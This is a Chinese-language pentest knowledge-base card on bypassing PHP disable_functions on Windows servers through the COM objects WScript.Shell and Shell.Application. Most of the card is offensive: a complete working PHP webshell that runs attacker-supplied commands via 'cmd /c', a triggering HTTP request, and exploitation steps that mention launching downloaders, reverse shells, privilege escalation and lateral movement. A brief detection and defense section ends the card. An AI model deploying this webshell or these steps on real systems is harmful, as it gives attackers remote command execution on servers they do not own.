---
id: web-php-rce-disable-functions-windows-com-wscript-shell
title: Windows PHP 用 COM 组件绕过 disable_functions：WScript.shell/Shell.Application 执行 cmd
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-windows-com-wscript-shell
tags:
- php
- windows
- com
- disable-functions
- wscript
- command-execution
- webshell
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:48:17+08:00'
  notes: 已对照原文与图01-04核对：图01 disable_functions 禁用 exec/system/passthru/shell_exec/proc_open/popen；图03 com.allow_dcom=1；图04 COM WScript.shell 执行 cmd=whoami 回显 desktop-6qp50dl\sd。原代码 exec("cmd /c".$command) 与卡片 PoC 一致。已把 PoC 注释中的 "desktop-xxxx\administrator" 按图04 更正为 desktop-6qp50dl\sd（knowledge 卡与 staging 草稿同步）。dedup 复核：库内无 COM 绕过 disable_functions 卡（LD_PRELOAD 卡仅一句提及 COM 替代），非同链重复。COM 属平台能力要求（Windows+com_dotnet），原文未标版本区间，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-disable-functions-windows-com-wscript-shell/
draft: false
kb_aliases:
- PHP COM 绕过 disable_functions
- WScript.shell 执行命令
- Shell.Application ShellExecute
- com.allow_dcom
- Windows webshell 执行命令
---

## 一句话结论

Windows 上的 PHP 若启用了 COM 扩展并允许创建 DCOM 对象（phpinfo 中 `com.allow_dcom=On`），即使 `system/exec/shell_exec/passthru/proc_open/popen` 全被 disable_functions 禁用，也可以在 webshell 里 `new COM('WScript.shell')` 调用 `exec()` 执行 `cmd /c` 命令并读取 StdOut，或用 `Shell.Application` 的 `ShellExecute` 启动命令，从而恢复命令执行。

## 原理

- disable_functions 只禁用 PHP 用户态函数，不会禁用 COM 扩展提供的 COM 对象调用能力；`com_dotnet` 扩展在 Windows 版 PHP 中默认编译，`new COM("WScript.shell")` 由 COM 运行时（ole32）实例化 Windows Script Host 的 COM 对象。
- `WScript.Shell::Exec("cmd /c ...")` 返回一个 WshScriptExec 对象，其 `StdOut.ReadAll()` 可以读出子进程输出，等价于同步命令执行并回显；`Shell.Application::ShellExecute("cmd","/c ...")` 则直接启动进程（无回显，适合弹 shell/下载）。
- 执行身份是 Web 服务进程账号（Apache/IIS 服务用户）；若该账号是管理员（phpStudy 等常见部署），命令即管理员权限。
- 触发前提是 COM 类可被脚本创建：旧版 PHP/部分环境需要在 php.ini 中开启 `com.allow_dcom=On`（phpinfo 可见）；现代 Windows 还对 DCOM 权限、UAC 有所限制，但 WScript.Shell 通常可用。
- 该手法不依赖任何被禁函数，也不落 .so/子进程劫持，属于「扩展能力残留」型绕过。

## 触发条件

- 目标为 Windows + PHP，`com_dotnet` 扩展启用（phpinfo 有 com_dotnet 段）。
- `com.allow_dcom=On`（若环境要求）且 Web 进程账号有权限创建 COM 对象。
- disable_functions 仅禁用了常规命令执行函数，未禁用 `COM` 类（disable_classes 为空或未含 COM）。
- 已获得 PHP 代码执行（webshell/文件包含等）。

## 利用步骤

1. phpinfo 或 `ini_get` 确认 `com.allow_dcom`、`disable_classes` 与 com_dotnet 扩展状态。
2. 上传/写入 COM 版 webshell：用 `new COM('WScript.shell')` 创建对象，`exec("cmd /c ".$cmd)` 执行并 `StdOut()->ReadAll()` 回显。
3. 访问 `shell.php?cmd=whoami` 验证；无回显时改用 `Shell.Application` 的 `ShellExecute` 启动下载器/反弹 shell。
4. 后续按 Windows 主机渗透流程做信息收集、提权与横向。

## PoC

```php
<?php
$wsh = isset($_GET['wsh']) ? $_GET['wsh'] : 'wscript';
if ($wsh == 'wscript') {
    $command = $_GET['cmd'];
    $wshit = new COM('WScript.shell') or die("Create Wscript.Shell Failed!");
    $exec = $wshit->exec("cmd /c".$command);
    $stdout = $exec->StdOut();
    $stroutput = $stdout->ReadAll();
    echo $stroutput;
} elseif ($wsh == 'application') {
    $command = $_GET['cmd'];
    $wshit = new COM("Shell.Application") or die("Shell.Application Failed!");
    $exec = $wshit->ShellExecute("cmd","/c ".$command);
} else {
    echo(0);
}
?>
```

```http
GET /shell.php?cmd=whoami HTTP/1.1
Host: target
# 回显：desktop-6qp50dl\sd（原文 Web 进程账号）
```

## 变体与关联

- 变体：`WScript.Shell` 还可 `Run` 启动无回显命令、读写注册表、创建快捷方式；`Shell.Application` 可 `ShellExecute` 打开 URL/文件。
- 变体：`COM('WScript.shell')` 被 disable_classes 禁用时，可尝试 `Shell.Application`、`Scripting.FileSystemObject`（文件操作）或 .NET `System.Diagnostics.Process`（如 `dotnet` 扩展/`PowerShell` 已在环境中）。
- 关联：[[web-php-rce-disable-functions-ld-preload]]——Linux 下的子进程预加载绕过，与本卡同属 disable_functions 绕过但平台/机制不同。
- 关联：[[web-php-rce-disable-functions-ffi-cdef-system]]——PHP 7.4+ 的 FFI 绕过。
- 限制：Linux 无 COM；com_dotnet 未编译/`com.allow_dcom=Off`/disable_classes 含 COM 时失效；Web 进程低权限时命令也低权限。

## 检测与防御

- 防御：`disable_classes=COM` 或移除 com_dotnet 扩展；关闭 `com.allow_dcom`；Web 服务账号降权并以低权限运行。
- 防御：启用 AppLocker/WDAC 限制 wscript/cscript/cmd 子进程；对 Web 进程创建的子进程做审计与拦截。
- 检测：Web 进程（w3wp/httpd/php-cgi）异常调用 ole32/COM 创建 WScript.Shell、启动 cmd/wscript/powershell；Sysmon Event 1 中父进程为 Web 服务的异常子进程；webshell 中出现 `new COM(` 特征。
